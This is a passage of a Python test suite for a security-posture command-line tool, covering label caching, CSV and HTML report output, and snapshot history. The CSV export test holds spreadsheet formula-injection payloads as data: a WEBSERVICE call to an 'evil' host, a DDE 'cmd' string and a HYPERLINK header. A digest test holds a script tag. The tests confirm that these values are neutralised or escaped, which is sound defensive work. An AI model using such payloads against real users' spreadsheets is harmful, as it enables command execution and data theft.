    Two things must hold: the declared type is translated to a DSL type, and the table is resolved from
    field metadata rather than from `field_collection`, whose values are stack-specific names."""
    import contextlib, io
    RAW = [
        {"friendly_name": "Crown Jewels", "field_name": "Crown_Jewels", "field_type": "Boolean",
         "field_collection": "SOME_STACK_SPECIFIC_NAME", "llmBusinessValue": "Assets the business cannot lose."},
        {"friendly_name": "PCI Scope", "field_name": "PCI_Scope", "field_type": "Str",
         "field_collection": "another_name", "llmBusinessValue": "In scope for PCI DSS."},
        {"friendly_name": "Joiner Risk", "field_name": "Joiner_Risk", "field_type": "Integer",
         "field_collection": "whatever", "llmBusinessValue": "Recent joiners with broad access."},
        {"friendly_name": "Orphaned", "field_name": "Not_A_Real_Field", "field_type": "Str",
         "field_collection": "x", "llmBusinessValue": "Label whose field no longer exists."},
    ]
    tmp = str(tmp_path)
    monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "_LABELS", None)
    m._FIELD_MAP.clear()
    # Crown_Jewels/PCI_Scope on asset, Joiner_Risk on user -- collection names deliberately unhelpful.
    m._FIELD_MAP["asset"] = {"Crown_Jewels": "Binary", "PCI_Scope": "String"}
    m._FIELD_MAP["user"] = {"Joiner_Risk": "Integer"}
    monkeypatch.setattr(m, "call", lambda method, ep, body=None, retries=1: RAW if "smartlabel" in ep else {})
    labels = m.load_labels()
    by = {l["name"]: l for l in labels}
    check("declared Boolean maps to the DSL's Binary", by["Crown Jewels"]["type"], "Binary")
    check("declared Str maps to the DSL's String", by["PCI Scope"]["type"], "String")
    check("Integer passes through", by["Joiner Risk"]["type"], "Integer")
    check("asset label resolved to the asset table", by["Crown Jewels"]["table"], "asset")
    check("user label resolved to the user table", by["Joiner Risk"]["table"], "user")
    check("business-value text is carried", by["Crown Jewels"]["purpose"],
          "Assets the business cannot lose.")
    check("label with no matching field is not queryable", by["Orphaned"]["queryable"], False)
    check("...and its table is unknown, not guessed", by["Orphaned"]["table"], None)
    check("cache written for the next process",
          any(f.startswith("labels.") for f in os.listdir(tmp)), True)

    check("exact business term resolves", [l["field"] for l in m.find_label("Crown Jewels")], ["Crown_Jewels"])
    check("substring resolves", [l["field"] for l in m.find_label("jewel")], ["Crown_Jewels"])
    check("near miss still resolves", [l["field"] for l in m.find_label("Crown Jewls")], ["Crown_Jewels"])
    check("unqueryable label never offered", [l["field"] for l in m.find_label("Orphaned")], [])
    check("nonsense term resolves to nothing", m.find_label("zzzz nothing"), [])

    # --refresh drops the cache so a label defined after the first run becomes visible. Nothing used
    # to invalidate this file, so it never did.
    RAW.append({"friendly_name": "New Label", "field_name": "PCI_Scope", "field_type": "Str",
                "field_collection": "x", "llmBusinessValue": "Defined after the cache was written."})
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        class A: search, table, refresh = None, None, None
        m.cmd_labels(A())
    check("a label defined after the cache is NOT seen without --refresh",
          json.loads(buf.getvalue())["labelsDefined"], 4)
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        class A: search, table, refresh = None, None, True
        m.cmd_labels(A())
    check("--refresh picks it up", json.loads(buf.getvalue())["labelsDefined"], 5)
    check("refresh-fields clears the labels cache too", m.drop_labels_cache(), True)
    check("...and is honest when there was nothing to clear", m.drop_labels_cache(), False)

    # Field metadata unreachable: every label resolves to no table, which is indistinguishable from
    # "they never defined that label". Persisting it would make one 403 hide every SmartLabel forever.
    monkeypatch.setattr(m, "_LABELS", None)
    m._FIELD_MAP.clear()
    monkeypatch.setattr(m, "CFG_DIR", os.path.join(tmp, "nometa"))
    monkeypatch.setattr(m, "call",
                        lambda method, ep, body=None, retries=1: (
                   RAW if "smartlabel" in ep else (_ for _ in ()).throw(RuntimeError("HTTP 403: Forbidden"))))
    labels = m.load_labels()
    check("labels still returned when metadata is unreachable", len(labels), 5)
    check("...marked provisional", m._LABELS_PROVISIONAL, True)
    check("...and NOT written to disk",
          os.path.isdir(m.CFG_DIR) and any(f.startswith("labels.") for f in os.listdir(m.CFG_DIR)), False)
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        class A: search, table, refresh = "Crown Jewels", None, None
        m.cmd_labels(A())
    out = json.loads(buf.getvalue())
    check("an unresolvable lookup is reported, not answered 'no match'",
          out.get("fieldMetadataUnavailable"), True)
    check("...and never claims the term isn't one of their labels",
          "simply not be one of them" in (out.get("note") or ""), False)

    # --- purpose text: full on a search, absent on a bare listing ---------------------------
    # The purpose blurbs run 180-300 characters each. Truncating them to 110 rather than dropping
    # them barely helped: measured on the demo stack, 151 truncated blurbs were 16,947 of the
    # payload's 42,895 characters -- 40%, ~4,200 tokens -- on a call whose question is "what
    # vocabulary exists here", which the name and field already answer.
    monkeypatch.setattr(m, "_LABELS", None)
    monkeypatch.setattr(m, "_LABELS_PROVISIONAL", False)
    monkeypatch.setattr(m, "CFG_DIR", os.path.join(tmp, "purpose"))
    monkeypatch.setattr(m, "call", lambda method, ep, body=None, retries=1: RAW if "smartlabel" in ep else {})
    m._FIELD_MAP["asset"] = {"Crown_Jewels": "Binary", "PCI_Scope": "String"}
    m._FIELD_MAP["user"] = {"Joiner_Risk": "Integer"}

    def labels_out(search=None, table=None):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            class A: pass
            a = A(); a.search, a.table, a.refresh = search, table, None
            m.cmd_labels(a)
        return json.loads(buf.getvalue())

    found = labels_out(search="Crown Jewels")
    check("a search keeps the purpose text in full", found["labels"][0].get("purpose"),
          "Assets the business cannot lose.")
    check("...and does not announce an omission", "purposeOmitted" in found, False)

    # A small listing is still detailed -- the threshold is about swamping an answer, not secrecy.
    few = labels_out()
    check("a listing under the detail threshold keeps purpose",
          any("purpose" in r for r in few["labels"]), True)

    # Past the threshold the prose goes, and its absence is stated rather than implied.
    RAW.extend([{"friendly_name": "Bulk %d" % i, "field_name": "PCI_Scope", "field_type": "Str",
                 "llmBusinessValue": "x" * 250} for i in range(20)])
    monkeypatch.setattr(m, "_LABELS", None)
    monkeypatch.setattr(m, "CFG_DIR", os.path.join(tmp, "purpose2"))
    many = labels_out()
    check("a large listing drops purpose entirely, not to a truncated stub",
          any("purpose" in r for r in many["labels"]), False)
    check("...and says the text exists so its absence isn't read as 'no description'",
          "--search" in (many.get("purposeOmitted") or ""), True)
    check("...while name/field/table/type -- the queryable part -- all survive",
          sorted(many["labels"][0].keys()), ["field", "name", "table", "type"])
    # Narrowing by table is a search-shaped act but not a search: still a listing.
    check("a table filter past the threshold also drops purpose",
          any("purpose" in r for r in labels_out(table="asset")["labels"]), False)

    # A scoped token can't read SmartLabels at all: degrade, don't fail the session. Needs a directory
    # with no cache in it -- the assertions above wrote one, and reading that back is correct.
    monkeypatch.setattr(m, "_LABELS", None)
    monkeypatch.setattr(m, "_LABELS_PROVISIONAL", False)
    monkeypatch.setattr(m, "CFG_DIR", os.path.join(tmp, "nocache"))
    monkeypatch.setattr(m, "call", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("HTTP 403: Forbidden")))
    check("403 on the endpoint degrades to empty", m.load_labels(), [])
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        class A: search, table, refresh = None, None, None
        m.cmd_labels(A())
    out = json.loads(buf.getvalue())
    check("...and says why rather than looking empty", "full User Generated token" in (out.get("note") or ""), True)


def test_csv_export(m, tmp_path):
    """CSV carries the rows; the envelope must still carry the caveats. A spreadsheet cannot hold
    "37% of records are unaccounted for", and dropping it silently would undo the point of measuring."""
    import contextlib, io
    tmp = tempfile.mkdtemp(dir=tmp_path)
    path = os.path.join(tmp, "out.csv")
    payload = {"table": "asset", "totalRecords": 1201, "shown": 2, "truncated": True,
               "note": "Showing 2 of 1201 matching records.",
               "rows": [{"Asset_Name": "A1", "IP_Address": ["10.0.0.1", "10.0.0.2"], "Risk_Score": 900},
                        {"Asset_Name": "A2", "IP_Address": None, "Risk_Score": None}]}
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.emit(dict(payload), "rows", "csv", path)
    env = json.loads(buf.getvalue())
    check("envelope keeps the truncation caveat", env.get("note"), payload["note"])
    check("envelope keeps the totals", (env.get("totalRecords"), env.get("shown")), (1201, 2))
    check("envelope reports rows written", env.get("rowsWritten"), 2)
    check("rows are not duplicated into the envelope", "rows" in env, False)
    raw = open(path, "rb").read()
    check("file starts with a BOM so Excel reads UTF-8", raw[:3], b"\xef\xbb\xbf")
    text = raw.decode("utf-8-sig")
    lines = [l for l in text.splitlines() if l.strip()]
    check("header row present", lines[0], "Asset_Name,IP_Address,Risk_Score")
    check("multi-value field flattened, not Python-repr'd", "10.0.0.1; 10.0.0.2" in lines[1], True)
    check("...and no list syntax leaks into a cell", "['" in text, False)
    check("None becomes empty, not the string None", lines[2], "A2,,")
    # JSON mode must be untouched by any of this.
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.emit(dict(payload), "rows", None, None)
    check("json mode still emits the whole payload", json.loads(buf.getvalue()).get("rows") is not None, True)

    # Formula neutralization: cell values originate in the customer's environment (asset and owner
    # names -- transitively, whatever feeds their connectors), and this file is tuned to be
    # double-clicked straight into Excel.
    check("a leading = is neutralized", m._csv_cell('=WEBSERVICE("http://evil")'), "'=WEBSERVICE(\"http://evil\")")
    check("...and DDE via +", m._csv_cell("+cmd|' /C calc'!A0"), "'+cmd|' /C calc'!A0")
    check("...and @", m._csv_cell("@SUM(1)"), "'@SUM(1)")
    check("...and a list whose first item is a formula", m._csv_cell(["=1+1", "b"]), "'=1+1; b")
    check("negative numbers stay numbers, not text", m._csv_cell(-5), -5)
    check("an ordinary name is untouched", m._csv_cell("web-01"), "web-01")

    # The header row too: column names come from the API, and a customer-named SmartLabel is data.
    import contextlib, io
    out = os.path.join(tempfile.mkdtemp(dir=tmp_path), "h.csv")
    m.emit({"rows": [{"=HYPERLINK(\"https://x.example\")": 1, "Asset_Name": "a"}]}, "rows", "csv", out)
    with open(out, encoding="utf-8-sig") as f:
        header = f.readline()
    check("a formula-shaped column name is neutralized in the header", header.startswith('"\'=HYPERLINK'), True)
    check("...and an ordinary column name is untouched", header.rstrip().endswith(",Asset_Name"), True)


def test_list(m, monkeypatch, capsys, tmp_path):
    """The default `list` (one page) reads count and rows from the same page-0 fetch -- the
    separate recordsPerPage:1 count call was pure duplication. Multi-page and --all keep the
    count-first shape on purpose: the cheap count lets every data page go out in one concurrent
    wave, where merging would serialize page 0 ahead of the rest."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    calls = []
    TOTAL = 120

    def fake_call(method, endpoint, body=None, retries=1):
        if "/metadata/" in endpoint:
            return {"metadata": [{"fieldName": "Asset_Name", "dataType": "String"},
                                 {"fieldName": "Risk_Score", "dataType": "Float"}]}
        calls.append(body["paging"])
        page, rpp = body["paging"]["page"], body["paging"]["recordsPerPage"]
        start = page * rpp
        n = max(0, min(TOTAL - start, rpp))
        return {"totalRecords": TOTAL,
                "data": [{"Asset_Name": "A%d" % (start + i), "Risk_Score": 5, "Extra_Field": "x"}
                         for i in range(n)]}

    def run(**kw):
        class A: pass
        a = A()
        a.table, a.where, a.select = "asset", None, None
        a.count_only, a.all, a.limit = False, False, 50
        a.format, a.out = None, None
        for k, v in kw.items():
            setattr(a, k, v)
        calls.clear()
        m.cmd_list(a)
        buf = capsys.readouterr().out
        return json.loads(buf)

    monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
    m._FIELD_MAP.clear()
    monkeypatch.setattr(m, "call", fake_call)
    out = run()
    check("default list costs ONE call", (out["apiCalls"], len(calls)), (1, 1))
    check("...rows honour the limit", out["shown"], 50)
    check("...the total comes from the same page", out["totalRecords"], 120)
    check("...truncation is still declared", out["truncated"], True)
    check("...and rows are projected to the selected fields", "Extra_Field" in out["rows"][0], False)

    out = run(limit=250)
    check("a multi-page list keeps count-first", (out["apiCalls"], len(calls)), (3, 3))  # count + 2 pages
    check("...returning everything", (out["shown"], out["truncated"]), (120, False))

    out = run(count_only=True)
    check("count-only costs one call", len(calls), 1)
    check("...returning the total", out["totalRecords"], 120)


def test_digest(m, monkeypatch):
    """A digest runs unattended, so a failed section must be named rather than quietly absent -- and its
    report tables must render row VALUES. _simple_table takes positional cells; handing it dicts renders
    the header names as data, which is exactly what happened the first time."""
    import contextlib, io
    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    # Configured, so an unmocked ldg_rebuild resolves s.example for real: ~16s of DNS and retry sleeps.
    monkeypatch.setattr(m, "ldg_rebuild", lambda: {})
    monkeypatch.setattr(m, "stack_metrics",
                        lambda: {"metrics": {"assetCount": 34229, "userCount": 10305,
                                             "avg30DaysAssetCount": 34164, "avg30DaysUserCount": 10067}})
    monkeypatch.setattr(m, "summarize_connectors",
                        lambda *a, **k: {"summary": {"connectorsEnabled": 19, "healthy": 2,
                                         "degraded": 9, "failing": 8, "idle": 0,
                                         "recordsLastRun": 93583},
                                         "failures": [{"service": "intune", "serviceCount": 2,
                                                       "message": "auth failed <script>"}]})
    monkeypatch.setattr(m, "summarize_by",
                        lambda t, b, w=None, **k: {"table": t, "by": b, "total": 34229, "complete": True,
                                                   "groups": [{"value": "1-low", "count": 16739}]})
    monkeypatch.setattr(m, "top_n",
                        lambda t, f, n, w=None, s=None, **k: {"table": t, "field": f,
                                                              "top": [{"Owner_Name": "U1", "Risk_Score": 1500}]})
    class A: table, by, field, top = "asset", None, "Risk_Score", 5
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_digest(A())
    d = json.loads(buf.getvalue())
    check("digest is tagged for the report renderer", d.get("generated"), "digest")
    check("all sections assembled",
          sorted(k for k in ("metrics", "connectors", "breakdown", "topUsers", "topAssets") if k in d),
          ["breakdown", "connectors", "metrics", "topAssets", "topUsers"])
    check("headline carries the 30-day averages", d["headline"]["assets30DayAvg"], 34164)
    check("headline surfaces failing connectors", d["headline"]["connectorsFailing"], 8)

    sub, stats, body = m._digest_html(d)
    check("report subtitle names the stack", "s.example" in sub, True)
    check("trend arrow computed against the average", "▲ 34,229" in body, True)
    check("percent delta shown", "+0.2%" in body, True)
    check("header names are NOT rendered as cell values", "<td>Measure</td>" in body, False)
    check("real coverage numbers rendered", "<td>93,583</td>" in body, True)
    check("untrusted connector message is escaped", "&lt;script&gt;" in body, True)
    check("...and not left raw", "<script>" in body, False)

    # One section failing must be reported, not silently dropped from a scheduled report.
    monkeypatch.setattr(m, "summarize_by",
                        lambda *a, **k: (_ for _ in ()).throw(RuntimeError("HTTP 403: Forbidden")))
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_digest(A())
    d2 = json.loads(buf.getvalue())
    check("failed section is named", [s["section"] for s in d2.get("sectionsUnavailable", [])], ["breakdown"])
    check("...and omitted rather than faked", "breakdown" in d2, False)
    check("other sections still present", "topUsers" in d2, True)
    _, _, body2 = m._digest_html(d2)
    check("the PDF says a section was unavailable", "Sections unavailable" in body2, True)


def test_multi_profile_report(m, tmp_path):
    """`report --input a.json b.json ...` renders one document with several subjects -- an identity
    plus each of its linked assets. The rules: nothing is aggregated across subjects, non-profile
    input is refused by name rather than rendered into something that looks deliberate, and a
    single-profile report must come out exactly as it did before this existed."""
    import contextlib, io, json as _json, os, tempfile

    user = {"type": "user",
            "identity": {"ownerName": "U1", "displayName": "Ada Lovelace", "title": "HR Director",
                         "department": "Human Resources", "emails": ["a@corp.example"]},
            "risk": {"score": 54.0, "level": "3-high", "ranking": 98.0, "factors": ["Threats Detected"]},
            "posture": {"mfa": [{"source": "okta_user", "configured": "no"}], "nonCompliance": []},
            "threats": {"leakedCredentialCount": 15, "dlpBehavioral": []},
            "linkedAssets": [{"asset": "HOST1", "level": "3-high", "os": "Ubuntu 16.04.7",
                              "ip": ["10.0.0.1"], "kev": 8, "encrypted": 0.0,
                              "otherHighRiskUsers": []}]}

    def asset(name, **kw):
        d = {"type": "asset",
             "identity": dict({"assetName": name, "hostName": [name], "ip": ["10.0.0.1"],
                               "os": "Ubuntu 16.04.7", "cloud": ["oci_instance"], "encrypted": 0.0,
                               "publicIps": []}, **kw.pop("ident", {})),
             "risk": {"score": 72.0, "level": "3-high", "ranking": 98.0, "factors": ["Not Encrypted"],
                      "dataClass": "Confidential"},
             "vulnerabilities": {"kevCount": 8, "critical": 2.0, "high": 2.0, "maxCvss": 9.8},
             "associatedUsers": {"highRiskUsers": []}}
        d.update(kw)
        return d

    subtitle, statcards, body = m._multi_profile_html([user, asset("HOST1"), asset("HOST2")])
    check("every subject is rendered",
          (body.count("<section class='subj"), body.count("class='subject'")), (3, 3))
    check("the identity is marked as such", "class='subj identity'" in body, True)
    check("each subject is named", ("Ada Lovelace" in body, "HOST1" in body, "HOST2" in body),
          (True, True, True))
    check("each subject keeps its own findings", body.count("Key findings"), 3)
    check("...and its own recommendations", body.count("Recommended actions"), 3)
    check("...and its own stat row", body.count("class='stats'"), 3)
    check("subtitle counts the subjects", subtitle, "3 subjects: 1 identity, 2 linked assets")
    check("a contents line lists them", "In this report" in body, True)
    # A "total KEVs" across an identity and its own linked assets counts the same finding twice.
    check("nothing is aggregated into a top-level stat row", statcards, "")

    # Layout hooks: asset bodies flow in two columns, an identity body does not (its linked-assets
    # table is 7 columns wide). Both are CSS-only concerns, but the classes have to be emitted.
    check("asset bodies opt into two columns", body.count("class='pbody cols'"), 2)
    check("...and the identity body does not", body.count("class='pbody'"), 1)
    check("the graph is grouped with its label so the pair can float", "class='graphbox'" in body, True)
    check("the asset table is grouped so the pair can span both columns",
          body.count("class='assetbox'"), 2)

    # Pluralisation, and the singular case.
    sub1, _, _ = m._multi_profile_html([user, asset("HOST1")])
    check("one asset is singular", sub1, "2 subjects: 1 identity, 1 linked asset")
    sub0, _, _ = m._multi_profile_html([asset("HOST1"), asset("HOST2")])
    check("assets alone still count honestly", sub0, "2 subjects: 0 identity, 2 linked assets")

    # An uninformative "None." section is dropped when stacked, but a real one survives: an asset's
    # "Associated high-risk users: None recorded." means no lateral path, which is a finding.
    check("empty label+None pairs are dropped", "Linked source identities" in body, False)
    check("...but 'None recorded' survives, it means no lateral path",
          "None recorded." in body, True)
    _, _, solo = m._profile_html(user)
    check("a single-subject report still shows the empty section",
          "Linked source identities" in solo, True)

    # A missing score is "not reported", never a number and never 0.
    _, name, desc = m._profile_subject({"type": "asset", "identity": {"assetName": "H"},
                                        "risk": {"score": None, "level": None}})
    check("an unscored subject says not reported", "Risk not reported" in desc, True)
    check("...and its level is unknown, not blank", "(unknown)" in desc, True)

    # --- the CLI ----------------------------------------------------------------------------------
    tmp = tempfile.mkdtemp(dir=tmp_path)
    paths = []
    for i, d in enumerate([user, asset("HOST1"), asset("HOST2")]):
        p = os.path.join(tmp, "p%d.json" % i)
        with open(p, "w", encoding="utf-8") as f:
            _json.dump(d, f)
        paths.append(p)
    notprofile = os.path.join(tmp, "top.json")
    with open(notprofile, "w", encoding="utf-8") as f:
        _json.dump({"table": "asset", "field": "Risk_Score", "top": [{"Asset_Name": "X"}]}, f)

    class R:
        input, out, title, date, html = paths, os.path.join(tmp, "multi.html"), "T", "2026-08-21", True

    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_report(R())
    written = _json.loads(buf.getvalue())["written"]
    html = open(written, encoding="utf-8").read()
    check("the CLI renders every subject", html.count("class='subject'"), 3)
    check("...with the requested title", "<title>T</title>" in html, True)
    check("...and names the stack it came from", "stack <code>" in html, True)

    # Mixing shapes is refused, and the message names the offending file -- rendering a `top` beside
    # a profile would produce a document that looks deliberate.
    class BAD(R):
        input = [paths[0], notprofile]
    err = io.StringIO()
    try:
        with contextlib.redirect_stderr(err):     # die() writes to stderr, not stdout
            m.cmd_report(BAD())
        rc = 0
    except SystemExit as e:
        rc = e.code
    check("a non-profile input is refused", rc, 2)
    payload = _json.loads(err.getvalue())
    check("...naming the file", "top.json" in payload["error"], True)
    check("...and saying what multiple inputs are for", "profile" in payload["error"], True)

    # The single-input and stdin paths must be untouched by all of the above.
    class ONE(R):
        input, out = [paths[1]], os.path.join(tmp, "one.html")
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        m.cmd_report(ONE())
    one = open(_json.loads(buf.getvalue())["written"], encoding="utf-8").read()
    check("a single profile emits no multi-subject markup",
          ("class='subj" in one, "class='pbody" in one, "In this report" in one),
          (False, False, False))
    check("...and still renders its own findings", "Key findings" in one, True)


def _snap_digest():
    """A digest payload shaped like the real one, for reducing to a snapshot record."""
    return {
        "generated": "digest", "stack": "s.example", "table": "asset", "rankedBy": "Risk_Score",
        "topN": 2,
        "metrics": {"metrics": {"assetCount": 34229, "userCount": 10305, "date": "2026-08-05",
                                "avg30DaysAssetCount": 34164, "avg30DaysUserCount": 10067}},
        "connectors": {"fetched": {"profiles": "ok", "ingestion": "ok"},
                       "summary": {"connectorsEnabled": 4, "healthy": 1, "degraded": 1, "failing": 2,
                                   "idle": 0, "lastIngestUtc": "2026-08-05T14:58:00Z"},
                       "connectors": [{"connector": "crowdstrike", "health": "ok"},
                                      {"connector": "tenable", "health": "degraded"},
                                      {"connector": "intune", "health": "failing"},
                                      {"connector": "azure", "health": "failing"}]},
        "breakdown": {"table": "asset", "by": "Risk_Level", "fieldType": "String", "total": 34229,
                      "sampledForValues": 800, "distinctValuesSeen": 3, "complete": True,
                      "accountedRecords": 34229,
                      "groups": [{"value": "1-low", "count": 29899, "percent": 87.4},
                                 {"value": "2-medium", "count": 4210, "percent": 12.3},
                                 {"value": "3-high", "count": 120, "percent": 0.4}]},
        "topUsers": {"table": "user", "field": "Risk_Score", "matchedAtThreshold": 900,
                     "totalInTail": 512, "apiCalls": 9,
                     "top": [{"Owner_Name": "Dana Whitfield", "Risk_Score": 1500},
                             {"Owner_Name": "Priya Raman", "Risk_Score": 1400}]},
        "topAssets": {"table": "asset", "field": "Risk_Score", "matchedAtThreshold": 1000,
                      "totalInTail": 2600, "truncated": True, "apiCalls": 21,
                      "note": "Tail spans 2600 records; only the first 2000 were read.",
                      "top": [{"Asset_Name": "PROD-DB-04", "IP_Address": ["10.4.1.9"],
                               "Risk_Score": 4120}]},
    }


def test_report_cleanup(m, monkeypatch, capsys, tmp_path):
    """The print-to-PDF temp HTML carries the same customer PII as the PDF. A double browser
    failure (e.g. two timeouts) used to propagate before the os.remove, orphaning it in the
    working tree -- where no gitignore rule covered it -- and killing the verb instead of
    degrading to the documented HTML fallback."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    inp = os.path.join(tmp, "in.json")
    with open(inp, "w", encoding="utf-8") as f:
        json.dump({"table": "asset", "totalRecords": 1, "shown": 1,
                   "rows": [{"Asset_Name": "SENSITIVE-HOST-01"}]}, f)
    out = os.path.join(tmp, "r.pdf")

    class A:
        title, date, html = None, None, False
    a = A(); a.input, a.out = inp, out

    monkeypatch.setattr(m, "load_config", lambda: ("s.example", "tok", None))
    monkeypatch.setattr(m, "_find_browser", lambda: "fake-chrome")

    def hang(*args):
        raise RuntimeError("browser hung twice")  # what a double TimeoutExpired surfaces as

    monkeypatch.setattr(m, "_print_to_pdf", hang)
    m.cmd_report(a)
    buf = capsys.readouterr().out
    res = json.loads(buf)
    check("a twice-failed browser still answers (HTML fallback)", res.get("format"), "html")
    check("...saying the conversion failed", "failed" in (res.get("note") or ""), True)
    check("...and the PII temp file is gone", os.path.exists(out + ".tmp.html"), False)
    check("...leaving only the declared fallback next to the input",
          sorted(os.listdir(tmp)), ["in.json", "r.pdf.html"])


def test_snapshots(m, monkeypatch, tmp_path):
    """Local snapshot storage (design/trends.md phase 1). Nothing here is reachable from a
    natural-language question yet -- SKILL.md gains no trend routing until phase 5 -- but the storage
    guarantees are the ones a trend built on top will inherit, so they are pinned now.

    The load-bearing one: a snapshot's `coverage` is mandatory and null-when-unreadable, because a
    vulnerability count that fell when its scanner broke is not an improvement. The number is real;
    only the interpretation is wrong, and nothing about the output looks partial."""
    import contextlib, io
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "load_config", lambda: ("demo.example.com", "tok", None))
    # --- round trip, and the schema is honoured rather than assumed -------------------------
    path = m._snapshots_path()
    check("history file is per-stack and JSONL", os.path.basename(path),
          "snapshots.demo.example.com.jsonl")
    rec = m.snapshot_record(_snap_digest())
    m.append_snapshot(rec)
    recs, skipped = m.load_snapshots(path)
    check("one appended record reads back", (len(recs), len(skipped)), (1, 0))
    check("record carries schema 1", recs[0].get("schema"), 1)
    check("one line per snapshot", len(open(path, encoding="utf-8-sig").read().strip().splitlines()), 1)
    m.append_snapshot(rec)
    recs, _ = m.load_snapshots(path)
    check("appending never rewrites history", len(recs), 2)

    # --- an unrecognised schema is skipped WITH A REASON, never coerced ---------------------
    with open(path, "a", encoding="utf-8") as f:
        f.write(json.dumps({"schema": 99, "totals": {"assets": 1}}) + "\n")
        f.write("{not json at all\n")
        f.write(json.dumps({"schema": 1, "stackDate": "2026-08-06", "totals": {"assets": 5}}) + "\n")
    recs, skipped = m.load_snapshots(path)
    check("forward-schema line is not parsed as history", len(recs), 3)
    check("...it is skipped, with the line numbered", [s["line"] for s in skipped], [3, 4])
    check("...and the reason names the schema it saw", "99" in skipped[0]["reason"], True)
    check("...and says which schema this build reads", "schema 1" in skipped[0]["reason"], True)
    check("unparsable line is skipped, not fatal", skipped[1]["reason"], "line is not valid JSON")
    check("later valid records still load", recs[-1]["totals"]["assets"], 5)

    # --- per-stack isolation: two FQDNs never read each other's history ---------------------
    monkeypatch.setattr(m, "load_config", lambda: ("other.example.com", "tok", None))
    other = m._snapshots_path()
    check("a second stack gets its own file", other != path, True)
    orecs, _ = m.load_snapshots(other)
    check("...and starts empty rather than inheriting", len(orecs), 0)
    m.append_snapshot(m.snapshot_record(_snap_digest()))
    check("...writing it leaves the first stack's history alone", len(m.load_snapshots(path)[0]), 3)
    monkeypatch.setattr(m, "load_config", lambda: ("demo.example.com", "tok", None))

    # --- the record shape (design/trends.md §3) ---------------------------------------------
    check("stackDate comes from the API's own date", rec["stackDate"], "2026-08-05")
    check("takenAt is a UTC local-clock stamp", rec["takenAt"].endswith("Z") and len(rec["takenAt"]) == 20, True)
    check("totals captured", (rec["totals"]["assets"], rec["totals"]["users"]), (34229, 10305))
    check("...including the stack-side 30-day averages", rec["totals"]["assets30DayAvg"], 34164)
    check("coverage tally captured", (rec["coverage"]["connectorsEnabled"], rec["coverage"]["failing"]), (4, 2))
    check("failing connectors named, for the coverage check a trend needs",
          rec["coverage"]["failingNames"], ["azure", "intune"])
    check("degraded named separately rather than mislabelled failing",
          rec["coverage"]["degradedNames"], ["tenable"])
    check("last ingest recorded", rec["coverage"]["lastIngestAt"], "2026-08-05T14:58:00Z")
    b = rec["breakdowns"][0]
    check("breakdown groups become a {value: count} map", b["groups"],
          {"1-low": 29899, "2-medium": 4210, "3-high": 120})
    check("...with the completeness verdict carried through", (b["complete"], b["accountedRecords"]),
          (True, 34229))
    check("rankings trimmed to counts", (rec["rankings"][0]["totalInTail"], rec["rankings"][0]["top"]),
          (512, 2))
    check("...and a truncated tail stays flagged", rec["rankings"][1]["truncated"], True)

    # --- no customer identifier reaches disk (§5/§7: PII policy, not a size trim) -----------
    blob = open(path, encoding="utf-8-sig").read()
    for leak in ("Dana Whitfield", "Priya Raman", "PROD-DB-04", "10.4.1.9",
                 "Owner_Name", "Asset_Name", "IP_Address"):
        check("no %r in the written history" % leak, leak in blob, False)

    # --- coverage is mandatory: null + a stated reason, never a silent zero -----------------
    d = _snap_digest()
    d["connectors"]["fetched"]["profiles"] = "HTTP 403: Forbidden"
    r2 = m.snapshot_record(d)
    check("unreadable connector health records coverage as null", r2["coverage"], None)
    check("...with the reason kept, not the misleading 0-failing tally",
          [s["section"] for s in r2["sectionsUnavailable"]], ["coverage"])
    check("...naming the HTTP status", "403" in r2["sectionsUnavailable"][0]["error"], True)
    check("the coverage key is present, never omitted", "coverage" in r2, True)

    d = _snap_digest()
    del d["connectors"]
    d["sectionsUnavailable"] = [{"section": "connectors", "error": "HTTP 403: Forbidden"}]
    r3 = m.snapshot_record(d)
    check("a failed connectors section also yields coverage null", r3["coverage"], None)
    check("...and the original failure is preserved",
          [s["section"] for s in r3["sectionsUnavailable"]], ["connectors"])

    d = _snap_digest()
    d["connectors"]["fetched"]["ingestion"] = "HTTP 500: boom"
    r4 = m.snapshot_record(d)
    check("health readable but run history not is flagged, not assumed",
          r4["coverage"]["ingestionUnreadable"], True)

    # --- an incomplete breakdown is inherited, not laundered --------------------------------
    d = _snap_digest()
    d["breakdown"].update({"complete": False, "accountedRecords": 21549,
                           "unaccountedRecords": 12680, "note": "37% unaccounted"})
    r5 = m.snapshot_record(d)
    check("incomplete breakdown stays incomplete in history",
          (r5["breakdowns"][0]["complete"], r5["breakdowns"][0]["unaccountedRecords"]), (False, 12680))

    # --- a high-cardinality breakdown warns with its measured cost --------------------------
    d = _snap_digest()
    d["breakdown"].update({"by": "OS", "distinctValuesSeen": 51, "groupsCapped": 40})
    r6 = m.snapshot_record(d)
    w = r6["warnings"][0]
    check("expensive breakdown is flagged", w["breakdown"], "OS")
    check("...with the measured call cost, not a vague caution", w["estimatedCalls"], 50)
    check("...and points at the one-call alternative", "metric" in w["warning"], True)
    check("a 3-group breakdown warns about nothing", "warnings" in rec, False)

    # ...and the *next* run warns before spending the calls, from what the last one measured.
    # Cardinality can't be known in advance -- field metadata carries no values -- so the previous
    # measurement is the only honest pre-check, and it costs no API call.
